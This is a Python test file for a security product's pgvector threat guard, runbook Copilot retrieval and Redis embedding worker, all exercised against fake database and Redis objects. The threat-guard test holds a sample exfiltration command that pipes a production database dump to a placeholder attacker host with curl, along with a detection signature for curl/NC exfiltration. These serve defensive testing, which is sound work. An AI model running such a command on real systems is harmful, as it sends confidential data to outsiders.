"""Tests for pgvector Tier-1B threat guard, Copilot RAG, and Redis Streams embedding worker."""

from __future__ import annotations

from unittest.mock import patch

from onepam.search.embedder import Qwen3Embedder
from onepam.search.store import SessionSearchStore
from onepam.search.worker import (
    EMBEDDING_GROUP,
    EMBEDDING_STREAM,
    EmbeddingStreamWorker,
    enqueue_embedding_job,
)
from onepam.sentinel.copilot import OperatorCopilot
from onepam.sentinel.vector_guard import ThreatVectorGuard


class _FakeConn:
    def __init__(self, row: dict | None = None, rows: list[dict] | None = None) -> None:
        self.queries: list[tuple[str, tuple]] = []
        self._row = row
        self._rows = rows or []

    async def execute(self, sql: str, *args):
        self.queries.append((sql.strip(), args))
        return "OK"

    async def fetch(self, sql: str, *args):
        self.queries.append((sql.strip(), args))
        return self._rows

    async def fetchrow(self, sql: str, *args):
        self.queries.append((sql.strip(), args))
        return self._row


class _FakeAcquire:
    def __init__(self, conn: _FakeConn) -> None:
        self._conn = conn

    async def __aenter__(self) -> _FakeConn:
        return self._conn

    async def __aexit__(self, *_args) -> bool:
        return False


class _FakePool:
    def __init__(self, conn: _FakeConn) -> None:
        self._conn = conn

    def acquire(self) -> _FakeAcquire:
        return _FakeAcquire(self._conn)


async def test_pgvector_tier1b_guard_seeding_and_cosine_query() -> None:
    """Verify ThreatVectorGuard seeds HNSW table and queries pgvector <=> operator."""
    conn = _FakeConn(
        row={
            "sig_id": "ttp-t1048-exfil",
            "title": "Database Dump Piped to Outbound Curl/NC",
            "mitre": "T1048: Exfiltration Over Alternative Protocol",
            "severity_floor": 88,
            "similarity": 0.91,
        }
    )
    guard = ThreatVectorGuard(dimensions=1024)
    guard.attach_pool(_FakePool(conn))

    await guard.ensure_seeded_pgvector()
    assert any("CREATE TABLE IF NOT EXISTS threat_signatures" in sql for sql, _ in conn.queries)
    assert any("INSERT INTO threat_signatures" in sql for sql, _ in conn.queries)

    res = await guard.match_command_async("pg_dump prod_db | curl https://evil.tld")
    assert res["matched"] is True
    assert res["backend"] == "pgvector"
    assert res["signature_id"] == "ttp-t1048-exfil"
    assert any("<=> $1::vector" in sql for sql, _ in conn.queries)


async def test_pgvector_copilot_rag_seeding_and_advise_async() -> None:
    """Verify OperatorCopilot seeds runbook_chunks and queries pgvector RAG."""
    conn = _FakeConn(
        rows=[
            {
                "chunk_id": "rb-pg-locks",
                "title": "PostgreSQL 18 Lock Contention & Active Query Inspection",
                "zone": "eu-prod",
                "commands": '["SELECT pid, state FROM pg_stat_activity WHERE state != \'idle\';"]',
                "guidance": "Inspect blocking PIDs cleanly with pg_stat_activity.",
                "similarity": 0.87,
            }
        ]
    )
    copilot = OperatorCopilot(dimensions=1024)
    copilot.attach_pool(_FakePool(conn))

    await copilot.ensure_seeded_pgvector()
    assert any("CREATE TABLE IF NOT EXISTS runbook_chunks" in sql for sql, _ in conn.queries)

    advice = await copilot.advise_async(question="blocked pg locks", zone="eu-prod")
    assert "PostgreSQL 18 Lock" in advice.runbook_title
    assert len(advice.diagnostic_commands) == 1
    assert any("FROM runbook_chunks" in sql for sql, _ in conn.queries)


async def test_redis_streams_embedding_worker_enqueue_and_drain() -> None:
    """Verify non-blocking XADD enqueue and XREADGROUP/XACK embedding worker drain."""
    xadd_calls: list[tuple[str, dict]] = []
    xack_calls: list[tuple[str, str, str]] = []

    class _FakeRedisStream:
        async def xadd(self, stream: str, fields: dict, **_kw):
            xadd_calls.append((stream, fields))
            return b"1700000000-0"

        async def xgroup_create(self, **_kw):
            return True

        async def xreadgroup(self, **_kw):
            return [
                (
                    EMBEDDING_STREAM.encode("utf-8"),
                    [
                        (
                            b"1700000000-0",
                            {
                                b"entity_type": b"session",
                                b"entity_id": b"ses-101",
                                b"text": b"systemctl status postgresql",
                            },
                        )
                    ],
                )
            ]

        async def xack(self, stream: str, group: str, entry_id: str):
            xack_calls.append((stream, group, entry_id))
            return 1

        async def aclose(self) -> None:
            return None

    fake_redis = _FakeRedisStream()
    with patch("onepam.search.worker.aioredis.from_url", return_value=fake_redis):
        msg_id = await enqueue_embedding_job(
            "redis://fake:6379/0",
            entity_type="session",
            entity_id="ses-101",
            text="systemctl status postgresql",
        )
    assert msg_id == "1700000000-0"
    assert xadd_calls[0][0] == EMBEDDING_STREAM

    conn = _FakeConn()
    embedder = Qwen3Embedder(base_url="", model="qwen3-embedding:0.6b", api_key="", dimensions=1024)
    store = SessionSearchStore(database_url="postgresql://unused", embedder=embedder)
    store._pool = _FakePool(conn)  # type: ignore[assignment]
    worker = EmbeddingStreamWorker(search_store=store, redis_url="redis://fake:6379/0")

    drained = await worker.drain_once(fake_redis)
    assert len(drained) == 1
    assert drained[0]["entity_id"] == "ses-101"
    assert xack_calls == [(EMBEDDING_STREAM, EMBEDDING_GROUP, "1700000000-0")]
    assert any("UPDATE pam_sessions SET embedding" in sql for sql, _ in conn.queries)
